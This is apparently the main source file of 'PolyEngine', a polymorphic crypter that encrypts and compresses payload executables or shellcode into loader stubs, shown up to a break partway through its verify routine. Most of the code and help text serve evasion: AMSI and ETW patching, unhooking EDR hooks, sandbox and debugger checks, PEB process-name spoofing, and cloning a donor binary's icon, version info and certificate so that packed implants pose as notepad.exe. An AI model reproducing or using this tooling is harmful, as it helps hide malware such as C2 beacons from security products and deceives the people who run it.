/*
 * ==========================================================================
 *  Builder.cpp – Main entry point of the PolyEngine
 * ==========================================================================
 *
 *  This program creates polymorphic PE applications. It's just a packer.
 *  Steps:
 *  1. Reads input file (target payload PE).
 *  2. Compresses it with LZNT1 to minimize the footprint.
 *  3. Encrypts the data using a multi-stage byte-per-byte substitution.
 *  4. Generates a mutated, polymorphic decryptor stub in memory.
 *  5. Embeds the package into the .rsrc section of a blank Stub.exe 
 *     using Win32 Resource APIs (BeginUpdateResource/UpdateResource).
 *  =========================================================================
 */

#include <Windows.h>
#include <wincrypt.h>
#include <imagehlp.h>
#include <stdio.h>
#include <string.h>

/* Our modules */
#include "..\Engine\Crypto.h"
#include "..\Engine\Compression.h"
#include "..\Engine\DecoyImports.h"
#include "..\Engine\EntropyCodec.h"
#include "..\Engine\PeBuilder.h"
#include "..\Engine\PayloadAead.h"
#include "..\Engine\PayloadEnvelope.h"
#include "..\Engine\MutationEngine.h"
#include "..\Engine\OpsecFlags.h"
#include "PeSigning.h"
#include "CloneMeta.h"
#include "UacManifest.h"

#pragma comment(lib, "Crypt32.lib")
#pragma comment(lib, "imagehlp.lib")

/* Djb2 with caller-supplied seed — seed is the first DWORD of the per-build
 * v2 key material.  Eliminates the fixed 0xDEADC0DE constant from both Builder
 * and stub.bin. */
static DWORD BuilderDjb2A(const char* s, DWORD seed) {
    DWORD h = seed;
    int   c;
    if (!s) return 0;
    while ((c = *s++)) h = ((h << 5) + h) + c;
    return h;
}

static BOOL GenerateBuildRandom(BYTE* out, DWORD len) {
    HCRYPTPROV hProv = 0;
    BOOL ok = FALSE;
    if (CryptAcquireContextA(&hProv, NULL, NULL, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT)) {
        ok = CryptGenRandom(hProv, len, out);
        CryptReleaseContext(hProv, 0);
    }
    return ok;
}

static void CopyBuildString(char* dst, size_t cap, const char* src) {
    if (!dst || cap == 0) return;
    dst[0] = '\0';
    if (!src || !*src) return;
    size_t len = strlen(src);
    if (len >= cap) len = cap - 1;
    memcpy(dst, src, len);
    dst[len] = '\0';
}

/* Build the v2 resource:
 *   entropy_encoded(control_record || payload_record) || footer
 * The caller owns the returned HeapAlloc buffer. */
static BOOL BuildV2Resource(const PAYLOAD_METADATA_V2* meta,
                            const BYTE* payload, DWORD payloadLen,
                            const BYTE key[POLY_AEAD_KEY_LEN],
                            const BYTE nonceControl[POLY_AEAD_NONCE_LEN],
                            const BYTE noncePayload[POLY_AEAD_NONCE_LEN],
                            BYTE** outResource, DWORD* outSize) {
    if (!meta || !payload || !payloadLen || !key || !nonceControl ||
        !noncePayload || !outResource || !outSize) return FALSE;

    *outResource = NULL;
    *outSize = 0;

    PAYLOAD_FOOTER footer;
    PayloadFormat_InitFooter(&footer, key, nonceControl, noncePayload,
                             (DWORD)sizeof(*meta), payloadLen);

    SIZE_T controlSize = sizeof(*meta) + POLY_AEAD_TAG_LEN;
    SIZE_T payloadCipherSize = (SIZE_T)payloadLen + POLY_AEAD_TAG_LEN;
    SIZE_T decodedSize = controlSize + payloadCipherSize;
    SIZE_T encodedSize = decodedSize * 2;
    SIZE_T resourceSize = encodedSize + sizeof(footer);
    if (decodedSize > 0xFFFFFFFFu || resourceSize > 0xFFFFFFFFu) return FALSE;

    BYTE* control = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, controlSize);
    BYTE* payloadCipher = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, payloadCipherSize);
    BYTE* records = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, decodedSize);
    BYTE* encoded = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, encodedSize);
    BYTE* resource = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, resourceSize);
    BOOL ok = FALSE;

    if (!control || !payloadCipher || !records || !encoded || !resource) goto cleanup;

    if (!PayloadAead_Seal(key, nonceControl, (const BYTE*)&footer, sizeof(footer),
                          (const BYTE*)meta, sizeof(*meta), control,
                          control + sizeof(*meta))) goto cleanup;
    if (!PayloadAead_Seal(key, noncePayload, (const BYTE*)&footer, sizeof(footer),
                          payload, payloadLen, payloadCipher,
                          payloadCipher + payloadLen)) goto cleanup;

    memcpy(records, control, controlSize);
    memcpy(records + controlSize, payloadCipher, payloadCipherSize);

    BYTE entropyAlphabet[16];
    EntropyDeriveAlphabet(key, entropyAlphabet);
    EntropyEncode(records, (DWORD)decodedSize, encoded, entropyAlphabet);

    memcpy(resource, encoded, encodedSize);
    memcpy(resource + encodedSize, &footer, sizeof(footer));

    *outResource = resource;
    *outSize = (DWORD)resourceSize;
    resource = NULL;
    ok = TRUE;

cleanup:
    SecureZeroMemory(&footer, sizeof(footer));
    if (control) { SecureZeroMemory(control, controlSize); HeapFree(GetProcessHeap(), 0, control); }
    if (payloadCipher) { SecureZeroMemory(payloadCipher, payloadCipherSize); HeapFree(GetProcessHeap(), 0, payloadCipher); }
    if (records) { SecureZeroMemory(records, decodedSize); HeapFree(GetProcessHeap(), 0, records); }
    if (encoded) { SecureZeroMemory(encoded, encodedSize); HeapFree(GetProcessHeap(), 0, encoded); }
    if (resource) HeapFree(GetProcessHeap(), 0, resource);
    return ok;
}

/* Pool of System32 process names used for PEB spoofing when --spoof-name is not specified. */
static const char* kSpoofPool[] = {
    "RuntimeBroker.exe",   /* UWP runtime broker — always running on modern Windows */
    "SgrmBroker.exe",      /* System Guard Runtime Monitor Broker                   */
    "WmiPrvSE.exe",        /* WMI Provider Host — very common background process    */
    "SearchIndexer.exe",   /* Windows Search Indexer                                */
    "taskhostw.exe",       /* Task Host Window — hosts background scheduled tasks   */
    "spoolsv.exe",         /* Print Spooler                                         */
    "wlrmdr.exe",          /* Windows Logon Reminder                                */
    "WMPDMC.exe",          /* Windows Media Player Device Manager Component         */
    "hvix64.exe",          /* Hyper-V Intel x64 Microkernel                        */
};
#define SPOOF_POOL_SIZE 9

/* ── --disable token lookup table ──────────────────────────────────────────
 *
 *  Single source of truth: every --disable token, the opsecFlags bit it sets,
 *  the help group it belongs to, and the help-text shown in --help all live
 *  in this one table.  Adding a new token = one line here.  The parser, the
 *  unknown-token error message, and the usage printer all iterate this array.
 *
 *  "all" is handled separately: it ORs every entry plus EVASION_FLAG_NO_ALL
 *  (fast-exit shortcut in Evasion_RunChecks).
 *
 *  Tokens are matched case-insensitively.  Multiple tokens may appear in one
 *  --disable argument separated by commas (e.g. --disable etw,peb,cpu),
 *  and --disable may be repeated on the command line.
 * ------------------------------------------------------------------------- */
typedef enum {
    DGROUP_OPSEC,
    DGROUP_SANDBOX,
} DISABLE_GROUP;

typedef struct {
    const char*   name;
    DWORD         flag;
    DISABLE_GROUP group;
    const char*   help;
} DISABLE_ENTRY;

static const DISABLE_ENTRY kDisableMap[] = {
    /* OPSEC technique disable */
    { "etw",       OPSEC_FLAG_NO_ETW,           DGROUP_OPSEC,   "EtwEventWrite patch (ETW telemetry)" },
    { "amsi",      OPSEC_FLAG_NO_AMSI,          DGROUP_OPSEC,   "AmsiScanBuffer patch (only when amsi.dll already loaded)" },
    { "blockdlls", OPSEC_FLAG_NO_BLOCKDLLS,     DGROUP_OPSEC,   "Keep blockdlls off (default; --blockdlls opts in)" },
    { "spoofing",  OPSEC_FLAG_NO_CALLSTACK,     DGROUP_OPSEC,   "Call-stack spoofing (synthetic-frame RSP pivot)" },
    { "peb",       OPSEC_FLAG_NO_PEB,           DGROUP_OPSEC,   "PEB path/cmdline spoof" },
    { "tls",       OPSEC_FLAG_NO_TLS,           DGROUP_OPSEC,   "TLS anti-debug callback" },
    /* Evasion check disable */
    { "hammer",    EVASION_FLAG_NO_HAMMER,      DGROUP_SANDBOX, "API-hammer timing delay (VirtualAlloc/Free loop)" },
    { "debugger",  EVASION_FLAG_NO_DEBUGGER,    DGROUP_SANDBOX, "Debugger detection (PEB flags / NtQueryInformationProcess)" },
    { "api-emu",   EVASION_FLAG_NO_API_EMU,     DGROUP_SANDBOX, "API emulation probe (RtlComputeCrc32 identity check)" },
    { "exec-ctrl", EVASION_FLAG_NO_EXEC_CTRL,   DGROUP_SANDBOX, "Execution-control semaphore (re-execution detection)" },
    { "sleep-fwd", EVASION_FLAG_NO_SLEEP_FWD,   DGROUP_SANDBOX, "Sleep-forwarding detection (timing)" },
    { "uptime",    EVASION_FLAG_NO_UPTIME,      DGROUP_SANDBOX, "System uptime check" },
    { "cpu",       EVASION_FLAG_NO_CPU_COUNT,   DGROUP_SANDBOX, "CPU count check (< 2 logical cores)" },
    { "screen",    EVASION_FLAG_NO_SCREEN_RES,  DGROUP_SANDBOX, "Screen resolution check (<= 1024 px width)" },
    { "files",     EVASION_FLAG_NO_RECENT_FILES,DGROUP_SANDBOX, "Recent-files count check (< 5 RecentDocs subkeys)" },
    { NULL, 0, DGROUP_OPSEC, NULL }
};

/* Prints "    name        help" lines for every entry whose group matches.
 * Used by PrintUsage to render OPSEC and Sandbox blocks from the same table. */
static void PrintDisableGroup(DISABLE_GROUP group) {
    for (int k = 0; kDisableMap[k].name; k++) {
        if (kDisableMap[k].group == group) {
            printf("    %-11s %s\n", kDisableMap[k].name, kDisableMap[k].help);
        }
    }
}

/* Prints space-separated valid token names and appends "all". */
static void PrintDisableTokens(void) {
    for (int k = 0; kDisableMap[k].name; k++) {
        printf("%s%s", (k > 0 ? " " : ""), kDisableMap[k].name);
    }
    printf(" all");
}

/* Parses a comma-separated list of disable tokens and ORs the corresponding
 * flags into *pFlags.  "all" disables every entry plus EVASION_FLAG_NO_ALL.
 * Returns FALSE and prints an error if an unknown token is encountered. */
static BOOL ApplyDisableList(const char* list, DWORD* pFlags) {
    char buf[256];
    strncpy_s(buf, sizeof(buf), list, _TRUNCATE);
    char* ctx = NULL;
    char* tok = strtok_s(buf, ",", &ctx);
    while (tok) {
        while (*tok == ' ') tok++;  /* trim leading spaces */

        if (_stricmp(tok, "all") == 0) {
            for (int k = 0; kDisableMap[k].name; k++)
                *pFlags |= kDisableMap[k].flag;
            *pFlags |= EVASION_FLAG_NO_ALL;
        } else {
            BOOL found = FALSE;
            for (int k = 0; kDisableMap[k].name; k++) {
                if (_stricmp(tok, kDisableMap[k].name) == 0) {
                    *pFlags |= kDisableMap[k].flag;
                    found = TRUE;
                    break;
                }
            }
            if (!found) {
                printf("[!] Unknown --disable token: \"%s\"\n", tok);
                printf("    Valid tokens: ");
                PrintDisableTokens();
                printf("\n");
                return FALSE;
            }
        }
        tok = strtok_s(NULL, ",", &ctx);
    }
    return TRUE;
}

/* -------------------------------------------------------------------------
 *  BUILD_CONFIG — every CLI-parsed parameter used by the pipeline.
 *  BuildInfectedPE receives only stub/output/resource; the rest feeds metadata,
 *  manifest, CloneMeta and signing. Filled by ParseArgs.
 * ------------------------------------------------------------------------- */
typedef struct {
    const char* targetPath;       /* argv[1]  — input PE/shellcode               */
    const char* outputPath;       /* argv[2]  — output exe                        */
    const char* stubPath;         /* --stub   — NULL = random stub_v*.bin          */
    char        stubPathBuf[MAX_PATH]; /* storage when resolving default pool     */
    BYTE        dll_indices[3];   /* --preset — default: PRINT (0, 1, 2)          */
    char        exportName[64];   /* --export — raw name, hashed post-parse       */
    char        exportArg[128];   /* --arg    — passed to export at runtime       */
    char        spoofExe[64];     /* --spoof-name — empty = random from pool      */
    char        semaphoreName[32];/* --exec-ctrl-name — empty = use default       */
    DWORD       sleepFwdMs;       /* --sleep-fwd-ms   — 0 = use default 500 ms    */
    DWORD       uptimeMin;        /* --uptime-min     — 0 = use default 2 min     */
    DWORD       hammerMs;         /* --hammer-s       — 0 = use default 3000 ms   */
    DWORD       opsecFlags;       /* --disable / --overload / --keep-alive / --unhook /
                                   * --unhook-all / --payload-stomp / --blockdlls /
                                   * --show-console / --amsi */
    const char* pfxPath;          /* --pfx       — NULL = no signing                  */
    const char* pfxPass;          /* --pfx-pass  — NULL = no password (or empty PFX)  */
    const char* tsUrl;            /* --ts-url    — NULL = sign without timestamp      */
    const char* cloneMetaPath;    /* --clone-meta — NULL = no identity cloning        */
    BOOL        uacElevate;       /* --uac       — embed requireAdministrator manifest */
} BUILD_CONFIG;

static void BuildConfig_Defaults(BUILD_CONFIG* cfg) {
    cfg->targetPath       = NULL;
    cfg->outputPath       = NULL;
    cfg->stubPath         = NULL;   /* NULL → resolve random stub_v*.bin later */
    cfg->stubPathBuf[0]   = '\0';
    cfg->dll_indices[0]   = 0;  /* PRINT preset */
    cfg->dll_indices[1]   = 1;
    cfg->dll_indices[2]   = 2;
    cfg->exportName[0]    = '\0';
    cfg->exportArg[0]     = '\0';
    cfg->spoofExe[0]      = '\0';
    cfg->semaphoreName[0] = '\0';
    cfg->sleepFwdMs       = 0;
    cfg->uptimeMin        = 0;
    cfg->hammerMs         = 0;
    cfg->opsecFlags       = OPSEC_FLAG_NO_BLOCKDLLS;   /* blockdlls is opt-in */
    cfg->pfxPath          = NULL;
    cfg->pfxPass          = NULL;
    cfg->tsUrl            = NULL;
    cfg->cloneMetaPath    = NULL;
    cfg->uacElevate       = FALSE;
}

/* -------------------------------------------------------------------------
 *  ParseArgs — minimal CLI argument parser.
 *  Returns FALSE for unknown options or missing values; invalid numeric values
 *  are currently mapped by atoi() to 0/default and still return TRUE.
 * ------------------------------------------------------------------------- */
static BOOL ParseArgs(int argc, char* argv[], BUILD_CONFIG* cfg) {
    if (argc < 3) return FALSE;

    cfg->targetPath = argv[1];
    cfg->outputPath = argv[2];

    for (int i = 3; i < argc; i++) {
        if (_stricmp(argv[i], "--stub") == 0 && i + 1 < argc) {
            cfg->stubPath = argv[++i];
        }
        else if (_stricmp(argv[i], "--preset") == 0 && i + 1 < argc) {
            const char* preset = argv[++i];
            if (_stricmp(preset, "PRINT") == 0) {
                cfg->dll_indices[0] = 0; cfg->dll_indices[1] = 1; cfg->dll_indices[2] = 2;
            } else if (_stricmp(preset, "MEDIA") == 0) {
                cfg->dll_indices[0] = 3; cfg->dll_indices[1] = 4; cfg->dll_indices[2] = 5;
            } else if (_stricmp(preset, "NETWORK") == 0) {
                cfg->dll_indices[0] = 6; cfg->dll_indices[1] = 7; cfg->dll_indices[2] = 8;
            } else if (_stricmp(preset, "WEB") == 0) {
                cfg->dll_indices[0] = 10; cfg->dll_indices[1] = 1; cfg->dll_indices[2] = 2;
            } else if (_stricmp(preset, "RANDOM") == 0) {
                /* CryptGenRandom fills a byte for each index, then mod 10 */
                HCRYPTPROV hProv = 0;
                BYTE rnd[3] = { 0 };
                if (CryptAcquireContextA(&hProv, NULL, NULL, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT)) {
                    CryptGenRandom(hProv, 3, rnd);
                    CryptReleaseContext(hProv, 0);
                }
                cfg->dll_indices[0] = rnd[0] % 10;
                cfg->dll_indices[1] = rnd[1] % 10;
                if (cfg->dll_indices[1] == cfg->dll_indices[0])       /* nudge to avoid stomp collision */
                    cfg->dll_indices[1] = (cfg->dll_indices[1] + 1) % 10;
                cfg->dll_indices[2] = rnd[2] % 10;
                if (cfg->dll_indices[2] == cfg->dll_indices[0] || cfg->dll_indices[2] == cfg->dll_indices[1])
                    cfg->dll_indices[2] = (cfg->dll_indices[2] + 1) % 10;
                if (cfg->dll_indices[2] == cfg->dll_indices[0] || cfg->dll_indices[2] == cfg->dll_indices[1])
                    cfg->dll_indices[2] = (cfg->dll_indices[2] + 1) % 10; /* two bumps guarantee uniqueness for 3 out of 10 */
            } else {
                printf("[!] Unknown preset: %s  (valid: PRINT, MEDIA, NETWORK, WEB, RANDOM)\n", preset);
                return FALSE;
            }
        }
        else if (_stricmp(argv[i], "--export") == 0 && i + 1 < argc) {
            /* Store raw name — hash computed after v2 key material is known */
            strncpy_s(cfg->exportName, sizeof(cfg->exportName), argv[++i], sizeof(cfg->exportName) - 1);
            cfg->exportName[sizeof(cfg->exportName) - 1] = '\0';
        }
        else if (_stricmp(argv[i], "--arg") == 0 && i + 1 < argc) {
            strncpy_s(cfg->exportArg, sizeof(cfg->exportArg), argv[++i], sizeof(cfg->exportArg) - 1);
            cfg->exportArg[sizeof(cfg->exportArg) - 1] = '\0';
        }
        else if (_stricmp(argv[i], "--spoof-name") == 0 && i + 1 < argc) {
            strncpy_s(cfg->spoofExe, sizeof(cfg->spoofExe), argv[++i], sizeof(cfg->spoofExe) - 1);
            cfg->spoofExe[sizeof(cfg->spoofExe) - 1] = '\0';
        }
        else if (_stricmp(argv[i], "--exec-ctrl-name") == 0 && i + 1 < argc) {
            strncpy_s(cfg->semaphoreName, sizeof(cfg->semaphoreName), argv[++i], sizeof(cfg->semaphoreName) - 1);
            cfg->semaphoreName[sizeof(cfg->semaphoreName) - 1] = '\0';
        }
        else if (_stricmp(argv[i], "--sleep-fwd-ms") == 0 && i + 1 < argc) {
            int v = atoi(argv[++i]);
            cfg->sleepFwdMs = (v > 0) ? (DWORD)v : 0;
        }
        else if (_stricmp(argv[i], "--uptime-min") == 0 && i + 1 < argc) {
            int v = atoi(argv[++i]);
            cfg->uptimeMin = (v > 0) ? (DWORD)v : 0;
        }
        else if (_stricmp(argv[i], "--hammer-s") == 0 && i + 1 < argc) {
            int v = atoi(argv[++i]);
            cfg->hammerMs = (v > 0) ? (DWORD)(v * 1000) : 0;
        }
        else if (_stricmp(argv[i], "--overload") == 0) {
            cfg->opsecFlags |= OPSEC_FLAG_MODULE_OVERLOAD;
        }
        else if (_stricmp(argv[i], "--keep-alive") == 0) {
            cfg->opsecFlags |= OPSEC_FLAG_KEEP_ALIVE;
        }
        else if (_stricmp(argv[i], "--unhook") == 0) {
            cfg->opsecFlags |= OPSEC_FLAG_UNHOOK;
        }
        else if (_stricmp(argv[i], "--unhook-all") == 0) {
            cfg->opsecFlags |= OPSEC_FLAG_UNHOOK | OPSEC_FLAG_UNHOOK_ALL;
        }
        else if (_stricmp(argv[i], "--payload-stomp") == 0) {
            cfg->opsecFlags |= OPSEC_FLAG_PAYLOAD_STOMP;
        }
        else if (_stricmp(argv[i], "--blockdlls") == 0) {
            cfg->opsecFlags &= ~OPSEC_FLAG_NO_BLOCKDLLS;
        }
        else if (_stricmp(argv[i], "--show-console") == 0) {
            cfg->opsecFlags |= OPSEC_FLAG_SHOW_CONSOLE;
        }
        else if (_stricmp(argv[i], "--amsi") == 0) {
            cfg->opsecFlags |= PAYLOAD_FLAG_AMSI_PATCH;
        }
        else if (_stricmp(argv[i], "--disable") == 0 && i + 1 < argc) {
            if (!ApplyDisableList(argv[++i], &cfg->opsecFlags)) return FALSE;
        }
        else if (_stricmp(argv[i], "--pfx") == 0 && i + 1 < argc) {
            cfg->pfxPath = argv[++i];
        }
        else if (_stricmp(argv[i], "--pfx-pass") == 0 && i + 1 < argc) {
            cfg->pfxPass = argv[++i];
        }
        else if (_stricmp(argv[i], "--ts-url") == 0 && i + 1 < argc) {
            cfg->tsUrl = argv[++i];
        }
        else if (_stricmp(argv[i], "--clone-meta") == 0 && i + 1 < argc) {
            cfg->cloneMetaPath = argv[++i];
            /* Fail fast for a clearer error; Phase 11 would fail anyway. */
            {
                HANDLE hTest = CreateFileA(cfg->cloneMetaPath, GENERIC_READ, FILE_SHARE_READ,
                                           NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
                if (hTest == INVALID_HANDLE_VALUE) {
                    fprintf(stderr, "[!] --clone-meta: file not found or unreadable: %s\n", cfg->cloneMetaPath);
                    return FALSE;
                }
                CloseHandle(hTest);
            }
        }
        else if (_stricmp(argv[i], "--uac") == 0) {
            cfg->uacElevate = TRUE;
        }
        else {
            printf("[!] Unknown option: %s\n", argv[i]);
            return FALSE;
        }
    }
    return TRUE;
}

/* -------------------------------------------------------------------------
 *  PrintUsage — single source for help text.  --disable tokens come straight
 *  out of kDisableMap so this can never drift from the parser.
 * ------------------------------------------------------------------------- */
static void PrintUsage(void) {
    printf("Usage: Builder.exe <input> <output> [OPTIONS]\n");
    printf("\n");
    printf("  <input>   Target PE (.exe/.dll) or raw shellcode (.bin)\n");
    printf("            Detected by MZ + PE signature + clean DOS reserved-area heuristic\n");
    printf("  <output>  Output executable\n");
    printf("\n");
    printf("Verify (standalone mode; must be argv[1]):\n");
    printf("  Builder.exe --verify <file>\n");
    printf("                             Check a packed output (PE32+, v2 footer, AEAD tags,\n");
    printf("                             stubSize) without running it. Exit 0 = OK, 1 = FAIL\n");
    printf("\n");
    printf("Loader:\n");
    printf("  --stub <path>              Loader stub PE  [default: random ./stub_v*.bin]\n");
    printf("  --preset PRINT|MEDIA|NETWORK|WEB|RANDOM\n");
    printf("                             Module stomping DLL preset  [default: PRINT]\n");
    printf("  --overload                 Module overloading instead of stomping\n");
    printf("                             (NtCreateSection/NtMapViewOfSection, not in PEB LDR)\n");
    printf("  --keep-alive               ExitThread(0) instead of ExitProcess\n");
    printf("                             (required for C2 implants that spawn their own threads)\n");
    printf("  --unhook                   Restore original .text bytes in ntdll/kernel32/kernelbase\n");
    printf("                             from \\KnownDlls\\ clean copies, overwriting EDR inline hooks\n");
    printf("  --unhook-all               --unhook plus every other KnownDlls-backed module [opt-in]\n");
    printf("                             (.rdata/EAT hooks and hardware breakpoints still remain)\n");
    printf("  --payload-stomp            Run the PE payload from a pool DLL image (MEM_IMAGE,\n");
    printf("                             disk-backed) instead of a private allocation [opt-in]\n");
    printf("  --blockdlls                Enable ProcessSignaturePolicy MicrosoftSignedOnly\n");
    printf("                             (blocks unsigned DLL loads; detectable) [opt-in]\n");
    printf("  --show-console             Show the CUI payload's console window and rebind\n");
    printf("                             stdin/stdout/stderr to it (interactive payloads)\n");
    printf("\n");
    printf("Payload  (PE/DLL only; ignored with a warning for shellcode):\n");
    printf("  --export <name>            DLL export to invoke after DllMain\n");
    printf("  --arg <string>             Argument passed to the export  [max 127 chars]\n");
    printf("\n");
    printf("Evasion customization (most checks ON; AMSI .NET-only; blockdlls opt-in):\n");
    printf("  --amsi                     Patch AmsiScanBuffer even for native payloads\n");
    printf("                             [default: only for .NET assemblies - a native payload\n");
    printf("                              gains nothing and the write is a behavioural signature]\n");
    printf("  --spoof-name <exe>         Process name for PEB spoof  [default: random from pool]\n");
    printf("                             Pool: RuntimeBroker.exe SgrmBroker.exe WmiPrvSE.exe\n");
    printf("                                   SearchIndexer.exe taskhostw.exe spoolsv.exe\n");
    printf("                                   wlrmdr.exe WMPDMC.exe hvix64.exe\n");
    printf("  --exec-ctrl-name <name>    Semaphore name for exec-ctrl check  [default: wuauctl]\n");
    printf("                             (max 31 chars)\n");
    printf("  --sleep-fwd-ms <ms>        Sleep duration for sleep-fwd check  [default: 500]\n");
    printf("                             Detection threshold: < ms - ms/10 elapsed\n");
    printf("  --uptime-min <minutes>     Uptime threshold for uptime check  [default: 2]\n");
    printf("  --hammer-s <seconds>       API-hammer delay duration  [default: 3]\n");
    printf("  --disable <token[,token]>  Disable one or more features (comma-separated, repeatable)\n");
    printf("\n");
    printf("  OPSEC tokens:\n");
    PrintDisableGroup(DGROUP_OPSEC);
    printf("\n");
    printf("  Sandbox/debug check tokens:\n");
    PrintDisableGroup(DGROUP_SANDBOX);
    printf("    %-11s %s\n", "all", "Disable every token listed above");
    printf("\n");
    printf("Identity spoofing:\n");
    printf("  --pfx <path>               PFX certificate container to sign the output with\n");
    printf("  --pfx-pass <password>      PFX passphrase  [omit if PFX has no password]\n");
    printf("  --ts-url <url>             RFC 3161 timestamp URL  [default: no timestamping]\n");
    printf("                             OPSEC: timestamping reveals build IP/time to the TSA.\n");
    printf("                             Enable only when signing from an isolated VM, or when\n");
    printf("                             you need the signature to survive cert revocation.\n");
    printf("                             Common URLs: http://timestamp.digicert.com\n");
    printf("                                          http://timestamp.sectigo.com\n");
    printf("                                          http://timestamp.globalsign.com/tsa/r6advanced1\n");
    printf("  --clone-meta <donor.exe>   Clone VERSIONINFO, icon, and cert directory from donor PE.\n");
    printf("                             Explorer 'Digital Signatures' shows donor's signer;\n");
    printf("                             Get-AuthenticodeSignature returns HashMismatch.\n");
    printf("                             Defeats visual inspection only — any signature verifier\n");
    printf("                             (signtool, WinVerifyTrust, AV) detects the mismatch.\n");
    printf("                             Name output to match donor OriginalFilename field.\n");
    printf("                             When combined with --pfx: real signature overwrites\n");
    printf("                             cloned cert; VERSIONINFO and icon are preserved.\n");
    printf("  --uac                      Embed a UAC elevation manifest (requireAdministrator).\n");
    printf("                             Output PE prompts for admin privileges on launch.\n");
    printf("                             Applied as Phase 10.5 (after packing, before signing).\n");
    printf("\n");
    printf("Examples:\n");
    printf("  Builder.exe implant.exe     packed.exe\n");
    printf("  Builder.exe shellcode.bin   packed.exe --keep-alive\n");
    printf("  Builder.exe beacon.dll      packed.exe --export Start --keep-alive\n");
    printf("  Builder.exe payload.dll     packed.exe --export Execute --arg \"calc.exe\"\n");
    printf("  Builder.exe implant.exe     packed.exe --preset NETWORK --disable etw,tls\n");
    printf("  Builder.exe implant.exe     packed.exe --pfx cert.pfx --pfx-pass hunter2\n");
    printf("  Builder.exe implant.exe     packed.exe --pfx cert.pfx --ts-url http://timestamp.digicert.com\n");
    printf("  Builder.exe implant.exe     notepad.exe --clone-meta C:\\Windows\\System32\\notepad.exe\n");
    printf("  Builder.exe implant.exe     notepad.exe --clone-meta notepad.exe --pfx self.pfx\n");
    printf("  Builder.exe implant.exe     packed.exe  --uac\n");
    printf("  Builder.exe implant.exe     packed.exe --show-console --disable all\n");
    printf("  Builder.exe implant.exe     notepad.exe --uac --clone-meta notepad.exe --pfx self.pfx\n");
}

/* Resolve default loader stub: random among stub_v*.bin that exist in the current
 * working directory.  The Stub project fans out to N binaries (N is a build-time
 * knob), so the count is enumerated instead of hardcoded.  --stub overrides this
 * (cfg->stubPath already set). */
static BOOL ResolveStubPath(BUILD_CONFIG* cfg) {
    if (cfg->stubPath && cfg->stubPath[0]) {
        DWORD attr = GetFileAttributesA(cfg->stubPath);
        if (attr == INVALID_FILE_ATTRIBUTES || (attr & FILE_ATTRIBUTE_DIRECTORY)) {
            fprintf(stderr, "[!] ERROR: stub not found: %s\n", cfg->stubPath);
            return FALSE;
        }
        printf("[*] Loader stub: %s (--stub)\n", cfg->stubPath);
        return TRUE;
    }

    enum { kMaxStubs = 64 };
    char found[kMaxStubs][MAX_PATH];
    int  nFound = 0;

    WIN32_FIND_DATAA fd;
    HANDLE hFind = FindFirstFileA("stub_v*.bin", &fd);
    if (hFind != INVALID_HANDLE_VALUE) {
        do {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            if (nFound == kMaxStubs) break;
            if (strncpy_s(found[nFound], MAX_PATH, fd.cFileName, _TRUNCATE) == 0)
                nFound++;
        } while (FindNextFileA(hFind, &fd));
        FindClose(hFind);
    }

    if (nFound == 0) {
        fprintf(stderr,
            "[!] ERROR: no stub_v*.bin in the current directory.\n"
            "    Build the Stub project (Release|x64) first, or pass --stub <path>.\n");
        return FALSE;
    }

    DWORD rnd = 0;
    HCRYPTPROV hProv = 0;
    if (CryptAcquireContextA(&hProv, NULL, NULL, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT)) {
        CryptGenRandom(hProv, sizeof(rnd), (BYTE*)&rnd);
        CryptReleaseContext(hProv, 0);
    }
    int pick = (int)(rnd % (DWORD)nFound);
    strncpy_s(cfg->stubPathBuf, sizeof(cfg->stubPathBuf), found[pick], _TRUNCATE);
    cfg->stubPath = cfg->stubPathBuf;
    printf("[*] Loader stub: %s (random from %d variant(s))\n", cfg->stubPath, nFound);
    return TRUE;
}

/* -------------------------------------------------------------------------
 *  --verify: v2 envelope validation of a packed output
 *
 *  Proves a build is structurally sound without executing it.  Everything is
 *  read-only: the file is mapped as a data image, the v2 footer is located by
 *  the same parser as the Stub, entropy decoding is repeated, and both AEAD
 *  records are authenticated before their sizes are reported.
 *
 *  Returns 0 when every check passes, 1 otherwise — becomes the process exit code.
 * ------------------------------------------------------------------------- */

typedef struct {
    int  count;          /* RT_RCDATA entries seen by the enum callback */
    BOOL isIntId;
    WORD id;
    char name[256];      /* only used for string-named entries */
} RCDATA_ID_CTX;

static BOOL CALLBACK VerifyCollectRcDataId(
    HMODULE hMod, LPCSTR lpszType, LPSTR lpszName, LONG_PTR lParam)
{
    (void)hMod; (void)lpszType;
    RCDATA_ID_CTX* ctx = (RCDATA_ID_CTX*)lParam;
    if (ctx->count++ == 0) {
        ctx->isIntId = IS_INTRESOURCE(lpszName);
        if (ctx->isIntId) {
            ctx->id = (WORD)(ULONG_PTR)lpszName;
        } else {
            /* String name: copy now — lpszName points to a temporary ANSI buffer. */
            strncpy_s(ctx->name, sizeof(ctx->name), lpszName, _TRUNCATE);
        }
    }
    return TRUE;
}

static BOOL CALLBACK VerifyCollectFirstLang(
    HMODULE hMod, LPCSTR lpszType, LPCSTR lpszName, WORD wLang, LONG_PTR lParam)
{
    (void)hMod; (void)lpszType; (void)lpszName;
    *(LANGID*)lParam = wLang;
    return FALSE;   /* first language is enough */
}

static int VerifyPackedFile(const char* path)
{
    BYTE*            fileBuf   = NULL;
    DWORD            fileSize  = 0;
    HMODULE          hMod      = NULL;
    HRSRC            hRes      = NULL;
    DWORD            resSize   = 0;
    BYTE*            pData     = NULL;
    BYTE*            decoded   = NULL;
    SIZE_T           encodedSize = 0;
    SIZE_T           decodedSize = 0;
    SIZE_T           controlCipherSize = 0;
    DWORD            fmtErr    = 0;
    PAYLOAD_FOOTER   footer;
    PAYLOAD_METADATA_V2 meta;
    RCDATA_ID_CTX    idCtx     = {0, FALSE, 0, {0}};
    LANGID           langId    = MAKELANGID(LANG_NEUTRAL, SUBLANG_NEUTRAL);
    LPCSTR           resName   = NULL;
    int              ret       = 1;   /* failure unless every check passes */

    printf("[*] File: %s\n", path);

